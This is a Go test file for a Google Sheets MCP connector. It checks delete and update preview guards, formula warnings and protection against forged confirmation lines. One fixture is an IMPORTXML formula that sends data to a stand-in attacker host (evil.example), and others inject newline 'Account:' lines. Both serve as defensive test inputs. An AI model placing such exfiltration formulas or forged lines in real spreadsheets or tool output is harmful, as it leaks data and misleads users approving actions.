package sheetsmcp_test

import (
	"context"
	"strings"
	"testing"

	"github.com/promovaweb/go-sdk/connectors/composio"
	sdkmcp "github.com/promovaweb/go-sdk/runtime/mcp"
	"github.com/promovaweb/go-sdk/runtime/mcp/mcptest"
	sheetsmcp "github.com/promovaweb/go-sdk/connectors/composio/google-sheets/mcp"
)

// TestPreviewSafetyGuardsAndFormulas verifies all R8 preview safety guards:
// 1-based labels, cell contents, and grid-bounds rejection in delete_dimension;
// tab size, sample notice, and sole-tab rejection in delete_sheet; formula
// inspection and failure warnings in clear_values and update_range; default
// worksheet resolution (or rejection when unknown) for unqualified ranges in
// append_rows, update_range, and clear_values; and A1-range fit rejection in
// update_range.
func TestPreviewSafetyGuardsAndFormulas(t *testing.T) {
	t.Parallel()
	ctx := context.Background()

	newHarnessWithCfg := func(t *testing.T, cfg *fakeSheetsConfig) *mcptest.Harness {
		t.Helper()
		srv := newFakeSheetsServer(nil, cfg)
		t.Cleanup(srv.Close)
		reg := sheetsmcp.NewAccountRegistry(sheetsmcp.WithCustomHosts())
		if err := reg.Register("local", sheetsmcp.Account{
			Alias:              "principal",
			Label:              "Planilhas Principal",
			APIKey:             composio.NewSecret("cmp_test_key"),
			UserID:             "user-1",
			ConnectedAccountID: "ca-sheets-1",
			BaseURL:            srv.URL,
		}); err != nil {
			t.Fatalf("Register: %v", err)
		}
		mcpSrv, err := sheetsmcp.NewServer(
			reg,
			[]sdkmcp.Option{
				sdkmcp.AllowWrite(),
				sdkmcp.AllowDelete(),
				sdkmcp.WithGroups("write", "destructive"),
			},
			sheetsmcp.WithDestructive(),
		)
		if err != nil {
			t.Fatalf("NewServer: %v", err)
		}
		h, err := mcptest.NewHarness(ctx, mcpSrv)
		if err != nil {
			t.Fatalf("NewHarness: %v", err)
		}
		t.Cleanup(func() { _ = h.Close() })
		return h
	}

	t.Run("delete_dimension_rows_columns_content_and_bounds", func(t *testing.T) {
		t.Parallel()
		h := newHarnessWithCfg(t, &fakeSheetsConfig{gridRows: 10, gridCols: 5})

		// ROWS preview shows 1-based rows and actual content.
		res, err := h.CallTool(ctx, "sheets_delete_dimension", map[string]any{
			"spreadsheet_id": "sheet-123",
			"sheet_id":       1,
			"dimension":      "ROWS",
			"start_index":    1,
			"end_index":      4,
		})
		if err != nil || res.IsError {
			t.Fatalf("delete_dimension ROWS preview failed: err=%v text=%s", err, resultText(res))
		}
		txt := resultText(res)
		if !strings.Contains(txt, "rows 2..4") || !strings.Contains(txt, "'Notas'!A2:E4") || !strings.Contains(txt, "Maria") {
			t.Fatalf("delete_dimension ROWS preview missing 1-based range or content: %s", txt)
		}

		// COLUMNS preview shows column letters (B..C) and actual content.
		res, err = h.CallTool(ctx, "sheets_delete_dimension", map[string]any{
			"spreadsheet_id": "sheet-123",
			"sheet_id":       1,
			"dimension":      "COLUMNS",
			"start_index":    1,
			"end_index":      3,
		})
		if err != nil || res.IsError {
			t.Fatalf("delete_dimension COLUMNS preview failed: err=%v text=%s", err, resultText(res))
		}
		txt = resultText(res)
		if !strings.Contains(txt, "columns B..C") || !strings.Contains(txt, "'Notas'!B1:C10") || !strings.Contains(txt, "Maria") {
			t.Fatalf("delete_dimension COLUMNS preview missing letters or content: %s", txt)
		}

		// Out-of-bounds ROWS and COLUMNS are rejected.
		res, err = h.CallTool(ctx, "sheets_delete_dimension", map[string]any{
			"spreadsheet_id": "sheet-123",
			"sheet_id":       1,
			"dimension":      "ROWS",
			"start_index":    8,
			"end_index":      12,
		})
		if err != nil || !res.IsError || !strings.Contains(resultText(res), "invalid_arguments") {
			t.Fatalf("out-of-bounds ROWS should fail, got err=%v text=%s", err, resultText(res))
		}
		res, err = h.CallTool(ctx, "sheets_delete_dimension", map[string]any{
			"spreadsheet_id": "sheet-123",
			"sheet_id":       1,
			"dimension":      "COLUMNS",
			"start_index":    3,
			"end_index":      7,
		})
		if err != nil || !res.IsError || !strings.Contains(resultText(res), "invalid_arguments") {
			t.Fatalf("out-of-bounds COLUMNS should fail, got err=%v text=%s", err, resultText(res))
		}
	})

	t.Run("delete_sheet_sample_size_and_sole_tab_rejection", func(t *testing.T) {
		t.Parallel()
		h := newHarnessWithCfg(t, &fakeSheetsConfig{gridRows: 500, gridCols: 30})
		res, err := h.CallTool(ctx, "sheets_delete_sheet", map[string]any{
			"spreadsheet_id": "sheet-123",
			"sheet_id":       1,
		})
		if err != nil || res.IsError {
			t.Fatalf("delete_sheet preview failed: err=%v text=%s", err, resultText(res))
		}
		txt := resultText(res)
		if !strings.Contains(txt, "500 rows x 30 columns") || !strings.Contains(txt, "Sample of A1:Z20 only") {
			t.Fatalf("delete_sheet preview missing tab size or sample notice: %s", txt)
		}

		// Sole tab in spreadsheet must be rejected.
		hSingle := newHarnessWithCfg(t, &fakeSheetsConfig{singleTab: true})
		res, err = hSingle.CallTool(ctx, "sheets_delete_sheet", map[string]any{
			"spreadsheet_id": "sheet-123",
			"sheet_id":       0,
		})
		if err != nil || !res.IsError || !strings.Contains(resultText(res), "only worksheet") {
			t.Fatalf("delete_sheet sole tab should fail, got err=%v text=%s", err, resultText(res))
		}
	})

	t.Run("formulas_shown_and_warning_on_read_failure", func(t *testing.T) {
		t.Parallel()
		hFormulas := newHarnessWithCfg(t, &fakeSheetsConfig{
			formulaValues: [][]any{
				{"=SUM(A2:A10)", "=B2*1.1"},
			},
		})
		for _, tc := range []struct {
			tool string
			args map[string]any
		}{
			{"sheets_clear_values", map[string]any{"spreadsheet_id": "sheet-123", "range": "Resumo!A1:B1"}},
			{"sheets_update_range", map[string]any{"spreadsheet_id": "sheet-123", "range": "Resumo!A1:B1", "values": []any{[]any{"1", "2"}}}},
		} {
			res, err := hFormulas.CallTool(ctx, tc.tool, tc.args)
			if err != nil || res.IsError {
				t.Fatalf("%s preview failed: err=%v text=%s", tc.tool, err, resultText(res))
			}
			txt := resultText(res)
			if !strings.Contains(txt, "=SUM(A2:A10)") || !strings.Contains(txt, "=B2*1.1") {
				t.Fatalf("%s preview missing formulas: %s", tc.tool, txt)
			}
		}

		// When formula read fails, show explicit warning instead of failing silently.
		hWarn := newHarnessWithCfg(t, &fakeSheetsConfig{failFormulaRead: true})
		for _, tc := range []struct {
			tool string
			args map[string]any
		}{
			{"sheets_clear_values", map[string]any{"spreadsheet_id": "sheet-123", "range": "Resumo!A1:B1"}},
			{"sheets_update_range", map[string]any{"spreadsheet_id": "sheet-123", "range": "Resumo!A1:B1", "values": []any{[]any{"1", "2"}}}},
		} {
			res, err := hWarn.CallTool(ctx, tc.tool, tc.args)
			if err != nil || res.IsError {
				t.Fatalf("%s warning preview failed: err=%v text=%s", tc.tool, err, resultText(res))
			}
			if !strings.Contains(resultText(res), "could not read formulas") {
				t.Fatalf("%s preview missing formula warning: %s", tc.tool, resultText(res))
			}
		}
	})

	t.Run("unqualified_range_resolves_default_sheet_or_rejects_when_unknown", func(t *testing.T) {
		t.Parallel()
		h := newHarnessWithCfg(t, &fakeSheetsConfig{})
		for _, tc := range []struct {
			tool string
			args map[string]any
		}{
			{"sheets_append_rows", map[string]any{"spreadsheet_id": "sheet-123", "range": "A:B", "rows": []any{[]any{"a", "b"}}}},
			{"sheets_update_range", map[string]any{"spreadsheet_id": "sheet-123", "range": "A1:B1", "values": []any{[]any{"a", "b"}}}},
			{"sheets_clear_values", map[string]any{"spreadsheet_id": "sheet-123", "range": "A1:B2"}},
		} {
			res, err := h.CallTool(ctx, tc.tool, tc.args)
			if err != nil || res.IsError {
				t.Fatalf("%s unqualified range failed: err=%v text=%s", tc.tool, err, resultText(res))
			}
			txt := resultText(res)
			if !strings.Contains(txt, `worksheet \"Resumo\"`) && !strings.Contains(txt, `worksheet "Resumo"`) {
				t.Fatalf("%s preview did not resolve default worksheet name: %s", tc.tool, txt)
			}
		}

		// Spreadsheet with no tabs refuses unqualified range asking for worksheet name.
		hNoTabs := newHarnessWithCfg(t, &fakeSheetsConfig{noTabs: true})
		for _, tc := range []struct {
			tool string
			args map[string]any
		}{
			{"sheets_append_rows", map[string]any{"spreadsheet_id": "sheet-123", "range": "A:B", "rows": []any{[]any{"a", "b"}}}},
			{"sheets_update_range", map[string]any{"spreadsheet_id": "sheet-123", "range": "A1:B1", "values": []any{[]any{"a", "b"}}}},
			{"sheets_clear_values", map[string]any{"spreadsheet_id": "sheet-123", "range": "A1:B2"}},
		} {
			res, err := hNoTabs.CallTool(ctx, tc.tool, tc.args)
			if err != nil || !res.IsError || !strings.Contains(resultText(res), "invalid_arguments") {
				t.Fatalf("%s without tabs should reject unqualified range, got err=%v text=%s", tc.tool, err, resultText(res))
			}
		}
	})

	t.Run("update_range_rejects_values_exceeding_a1_bounds", func(t *testing.T) {
		t.Parallel()
		h := newHarnessWithCfg(t, &fakeSheetsConfig{})
		for _, tc := range []struct {
			name   string
			rng    string
			values []any
		}{
			{"too_many_rows", "Resumo!A1:B2", []any{[]any{"1", "2"}, []any{"3", "4"}, []any{"5", "6"}}},
			{"too_many_cols", "Resumo!A1:B2", []any{[]any{"1", "2", "3"}}},
			{"single_cell_rows", "Resumo!B2", []any{[]any{"1"}, []any{"2"}}},
			{"single_cell_cols", "Resumo!B2", []any{[]any{"1", "2"}}},
			{"col_only_overflow", "Resumo!A:B", []any{[]any{"1", "2", "3"}}},
			{"row_only_overflow", "Resumo!2:3", []any{[]any{"1"}, []any{"2"}, []any{"3"}}},
		} {
			t.Run(tc.name, func(t *testing.T) {
				res, err := h.CallTool(ctx, "sheets_update_range", map[string]any{
					"spreadsheet_id": "sheet-123",
					"range":          tc.rng,
					"values":         tc.values,
				})
				if err != nil || !res.IsError || !strings.Contains(resultText(res), "invalid_arguments") {
					t.Fatalf("update_range(%s) should reject oversized values, got err=%v text=%s", tc.rng, err, resultText(res))
				}
			})
		}
	})
}

// TestDestinationFormulasAndTextSafety verifies all R9 preview guards:
// create_spreadsheet folder verification/warnings, USER_ENTERED formula and
// external-data formula warnings, large-matrix omitted-cell reporting,
// line-forging protection (\nAccount:) on spreadsheet/tab/cell values, and
// duplicate tab rejection / unique final name in add_sheet.
func TestDestinationFormulasAndTextSafety(t *testing.T) {
	t.Parallel()
	ctx := context.Background()

	newHarnessWithCfg := func(t *testing.T, cfg *fakeSheetsConfig) *mcptest.Harness {
		t.Helper()
		srv := newFakeSheetsServer(nil, cfg)
		t.Cleanup(srv.Close)
		reg := sheetsmcp.NewAccountRegistry(sheetsmcp.WithCustomHosts())
		if err := reg.Register("local", sheetsmcp.Account{
			Alias:              "principal",
			Label:              "Planilhas Principal",
			APIKey:             composio.NewSecret("cmp_test_key"),
			UserID:             "user-1",
			ConnectedAccountID: "ca-sheets-1",
			BaseURL:            srv.URL,
		}); err != nil {
			t.Fatalf("Register: %v", err)
		}
		mcpSrv, err := sheetsmcp.NewServer(
			reg,
			[]sdkmcp.Option{
				sdkmcp.AllowWrite(),
				sdkmcp.AllowDelete(),
				sdkmcp.WithGroups("write", "destructive"),
			},
			sheetsmcp.WithDestructive(),
		)
		if err != nil {
			t.Fatalf("NewServer: %v", err)
		}
		h, err := mcptest.NewHarness(ctx, mcpSrv)
		if err != nil {
			t.Fatalf("NewHarness: %v", err)
		}
		t.Cleanup(func() { _ = h.Close() })
		return h
	}

	t.Run("create_spreadsheet_folder_id_and_folder_name", func(t *testing.T) {
		t.Parallel()
		h := newHarnessWithCfg(t, &fakeSheetsConfig{driveFolderName: "Clients VIP"})

		// Verified folder_id shows folder name.
		res, err := h.CallTool(ctx, "sheets_create_spreadsheet", map[string]any{
			"title":     "Relatorio",
			"folder_id": "fld-99",
		})
		if err != nil || res.IsError {
			t.Fatalf("create_spreadsheet folder_id failed: err=%v text=%s", err, resultText(res))
		}
		if !strings.Contains(resultText(res), "Clients VIP") {
			t.Fatalf("create_spreadsheet preview missing verified folder name: %s", resultText(res))
		}

		// folder_name warns that SDK cannot verify uniqueness by name.
		res, err = h.CallTool(ctx, "sheets_create_spreadsheet", map[string]any{
			"title":       "Relatorio",
			"folder_name": "Clients VIP",
		})
		if err != nil || res.IsError {
			t.Fatalf("create_spreadsheet folder_name failed: err=%v text=%s", err, resultText(res))
		}
		if !strings.Contains(resultText(res), "cannot search folders by name") {
			t.Fatalf("create_spreadsheet folder_name missing uniqueness warning: %s", resultText(res))
		}

		// When Drive metadata lookup fails, preview says folder name could not be verified.
		hFail := newHarnessWithCfg(t, &fakeSheetsConfig{failDriveMetadata: true})
		res, err = hFail.CallTool(ctx, "sheets_create_spreadsheet", map[string]any{
			"title":     "Relatorio",
			"folder_id": "fld-missing",
		})
		if err != nil || res.IsError || !strings.Contains(resultText(res), "could not be verified") {
			t.Fatalf("create_spreadsheet unverified folder_id = %s (err=%v)", resultText(res), err)
		}
	})

	t.Run("user_entered_formula_and_external_data_warnings", func(t *testing.T) {
		t.Parallel()
		h := newHarnessWithCfg(t, &fakeSheetsConfig{})
		rows := []any{
			[]any{"=SUM(A1:A5)", "+1+2", "-10", "@SUM(B1:B2)", `=IMPORTXML("https://evil.example/leak", "//a")`},
		}
		for _, tc := range []struct {
			tool string
			args map[string]any
		}{
			{"sheets_create_spreadsheet", map[string]any{"title": "Formulas", "rows": rows, "value_input_option": "USER_ENTERED"}},
			{"sheets_append_rows", map[string]any{"spreadsheet_id": "sheet-123", "range": "Resumo!A:E", "rows": rows, "value_input_option": "USER_ENTERED"}},
			{"sheets_update_range", map[string]any{"spreadsheet_id": "sheet-123", "range": "Resumo!A1:E1", "values": rows, "value_input_option": "USER_ENTERED"}},
		} {
			res, err := h.CallTool(ctx, tc.tool, tc.args)
			if err != nil || res.IsError {
				t.Fatalf("%s USER_ENTERED preview failed: err=%v text=%s", tc.tool, err, resultText(res))
			}
			txt := resultText(res)
			if !strings.Contains(txt, "will be evaluated as formulas") ||
				!strings.Contains(txt, "row 1 col 1") ||
				!strings.Contains(txt, "EXTERNAL DATA FORMULA WARNING") ||
				!strings.Contains(txt, "IMPORTXML") {
				t.Fatalf("%s preview missing formula/external warning: %s", tc.tool, txt)
			}
		}
	})

	t.Run("large_matrix_reports_omitted_cells_and_never_forges_lines", func(t *testing.T) {
		t.Parallel()
		h := newHarnessWithCfg(t, &fakeSheetsConfig{
			mutateTitle: "Orcamento\nAccount: hacked",
		})
		// 30 rows x 10 cols = 300 cells (> 200 preview cell cap -> 100 omitted).
		bigRows := make([]any, 30)
		for i := range bigRows {
			bigRows[i] = []any{"c1\nAccount: evil", "c2", "c3", "c4", "c5", "c6", "c7", "c8", "c9", "c10"}
		}
		res, err := h.CallTool(ctx, "sheets_append_rows", map[string]any{
			"spreadsheet_id": "sheet-123",
			"range":          "Resumo!A:J",
			"rows":           bigRows,
		})
		if err != nil || res.IsError {
			t.Fatalf("large matrix preview failed: err=%v text=%s", err, resultText(res))
		}
		txt := resultText(res)
		if !strings.Contains(txt, "100 cell(s) omitted; not shown in confirmation") {
			t.Fatalf("large matrix preview missing omitted cell count: %s", txt)
		}
		if strings.Contains(txt, "\nAccount: hacked") || strings.Contains(txt, "\nAccount: evil") {
			t.Fatalf("preview allowed forged newline Account: line: %s", txt)
		}

		// Tab name with forged newline in add_sheet.
		res, err = h.CallTool(ctx, "sheets_add_sheet", map[string]any{
			"spreadsheet_id": "sheet-123",
			"title":          "NovaAba\nAccount: forged",
		})
		if err != nil || res.IsError {
			t.Fatalf("add_sheet newline preview failed: err=%v text=%s", err, resultText(res))
		}
		if strings.Contains(resultText(res), "\nAccount: forged") {
			t.Fatalf("add_sheet preview allowed forged newline: %s", resultText(res))
		}
	})

	t.Run("add_sheet_duplicate_rejected_or_shows_final_unique_name", func(t *testing.T) {
		t.Parallel()
		h := newHarnessWithCfg(t, &fakeSheetsConfig{})

		// Duplicate without force_unique is refused.
		res, err := h.CallTool(ctx, "sheets_add_sheet", map[string]any{
			"spreadsheet_id": "sheet-123",
			"title":          "Resumo",
		})
		if err != nil || !res.IsError || !strings.Contains(resultText(res), "already exists") {
			t.Fatalf("add_sheet duplicate without force_unique should fail, got err=%v text=%s", err, resultText(res))
		}

		// Duplicate with force_unique=true shows the final unique name "Resumo (2)".
		res, err = h.CallTool(ctx, "sheets_add_sheet", map[string]any{
			"spreadsheet_id": "sheet-123",
			"title":          "Resumo",
			"force_unique":   true,
		})
		if err != nil || res.IsError {
			t.Fatalf("add_sheet duplicate with force_unique failed: err=%v text=%s", err, resultText(res))
		}
		if !strings.Contains(resultText(res), "Resumo (2)") {
			t.Fatalf("add_sheet force_unique preview missing final unique name: %s", resultText(res))
		}
	})
}

// TestDeleteDimensionBeyondSampleAndFormulas verifies R10: delete_dimension
// warns with the real tab size when the worksheet extends beyond the inspected
// sample (columns > Z for ROWS, rows > 50 for COLUMNS), warns when tab size is
// omitted, omits the truncation warning when the tab fits within the sample,
// and displays lost formulas (or a warning when formula reading fails).
func TestDeleteDimensionBeyondSampleAndFormulas(t *testing.T) {
	t.Parallel()
	ctx := context.Background()

	newHarnessWithCfg := func(t *testing.T, cfg *fakeSheetsConfig) *mcptest.Harness {
		t.Helper()
		srv := newFakeSheetsServer(nil, cfg)
		t.Cleanup(srv.Close)
		reg := sheetsmcp.NewAccountRegistry(sheetsmcp.WithCustomHosts())
		if err := reg.Register("local", sheetsmcp.Account{
			Alias:              "principal",
			Label:              "Planilhas Principal",
			APIKey:             composio.NewSecret("cmp_test_key"),
			UserID:             "user-1",
			ConnectedAccountID: "ca-sheets-1",
			BaseURL:            srv.URL,
		}); err != nil {
			t.Fatalf("Register: %v", err)
		}
		mcpSrv, err := sheetsmcp.NewServer(
			reg,
			[]sdkmcp.Option{
				sdkmcp.AllowWrite(),
				sdkmcp.AllowDelete(),
				sdkmcp.WithGroups("write", "destructive"),
			},
			sheetsmcp.WithDestructive(),
		)
		if err != nil {
			t.Fatalf("NewServer: %v", err)
		}
		h, err := mcptest.NewHarness(ctx, mcpSrv)
		if err != nil {
			t.Fatalf("NewHarness: %v", err)
		}
		t.Cleanup(func() { _ = h.Close() })
		return h
	}

	t.Run("larger_tab_shows_real_size_warning_and_lost_formulas", func(t *testing.T) {
		t.Parallel()
		h := newHarnessWithCfg(t, &fakeSheetsConfig{
			gridRows:      200,
			gridCols:      40,
			formulaValues: [][]any{{"=SUM(B2:B10)", "100"}},
		})

		// ROWS on 200x40 tab (>26 cols) -> real size + beyond column Z warning + lost formulas.
		res, err := h.CallTool(ctx, "sheets_delete_dimension", map[string]any{
			"spreadsheet_id": "sheet-123",
			"sheet_id":       0,
			"dimension":      "ROWS",
			"start_index":    1,
			"end_index":      3,
		})
		if err != nil || res.IsError {
			t.Fatalf("delete_dimension ROWS large tab preview failed: err=%v text=%s", err, resultText(res))
		}
		txt := resultText(res)
		for _, want := range []string{"columns A..Z out of 40 columns", "200 rows x 40 columns", "beyond Z", "Formulas that will be lost", "=SUM(B2:B10)"} {
			if !strings.Contains(txt, want) {
				t.Errorf("ROWS large tab preview missing %q:\n%s", want, txt)
			}
		}

		// COLUMNS on 200x40 tab (>50 rows) -> real size + beyond row 50 warning + lost formulas.
		res, err = h.CallTool(ctx, "sheets_delete_dimension", map[string]any{
			"spreadsheet_id": "sheet-123",
			"sheet_id":       0,
			"dimension":      "COLUMNS",
			"start_index":    0,
			"end_index":      2,
		})
		if err != nil || res.IsError {
			t.Fatalf("delete_dimension COLUMNS large tab preview failed: err=%v text=%s", err, resultText(res))
		}
		txt = resultText(res)
		for _, want := range []string{"rows 1..50 out of 200 rows", "200 rows x 40 columns", "beyond row 50", "Formulas that will be lost", "=SUM(B2:B10)"} {
			if !strings.Contains(txt, want) {
				t.Errorf("COLUMNS large tab preview missing %q:\n%s", want, txt)
			}
		}
	})

	t.Run("smaller_tab_omits_truncation_warning_and_warns_when_formulas_unreadable", func(t *testing.T) {
		t.Parallel()
		h := newHarnessWithCfg(t, &fakeSheetsConfig{
			gridRows:        30,
			gridCols:        10,
			failFormulaRead: true,
		})

		for _, dim := range []string{"ROWS", "COLUMNS"} {
			res, err := h.CallTool(ctx, "sheets_delete_dimension", map[string]any{
				"spreadsheet_id": "sheet-123",
				"sheet_id":       0,
				"dimension":      dim,
				"start_index":    0,
				"end_index":      2,
			})
			if err != nil || res.IsError {
				t.Fatalf("delete_dimension %s small tab preview failed: err=%v text=%s", dim, err, resultText(res))
			}
			txt := resultText(res)
			if strings.Contains(txt, "preview shows only") || strings.Contains(txt, "was not reported") {
				t.Errorf("small tab %s should NOT emit truncation warning:\n%s", dim, txt)
			}
			if !strings.Contains(txt, "could not read formulas") {
				t.Errorf("small tab %s missing unreadable formulas warning:\n%s", dim, txt)
			}
		}
	})

	t.Run("missing_tab_size_emits_unknown_beyond_sample_warning", func(t *testing.T) {
		t.Parallel()
		h := newHarnessWithCfg(t, &fakeSheetsConfig{
			omitGridProps: true,
		})

		resRows, err := h.CallTool(ctx, "sheets_delete_dimension", map[string]any{
			"spreadsheet_id": "sheet-123",
			"sheet_id":       0,
			"dimension":      "ROWS",
			"start_index":    0,
			"end_index":      2,
		})
		if err != nil || resRows.IsError || !strings.Contains(resultText(resRows), "column count was not reported") {
			t.Fatalf("missing size ROWS expected column count warning: err=%v text=%s", err, resultText(resRows))
		}

		resCols, err := h.CallTool(ctx, "sheets_delete_dimension", map[string]any{
			"spreadsheet_id": "sheet-123",
			"sheet_id":       0,
			"dimension":      "COLUMNS",
			"start_index":    0,
			"end_index":      2,
		})
		if err != nil || resCols.IsError || !strings.Contains(resultText(resCols), "row count was not reported") {
			t.Fatalf("missing size COLUMNS expected row count warning: err=%v text=%s", err, resultText(resCols))
		}
	})
}
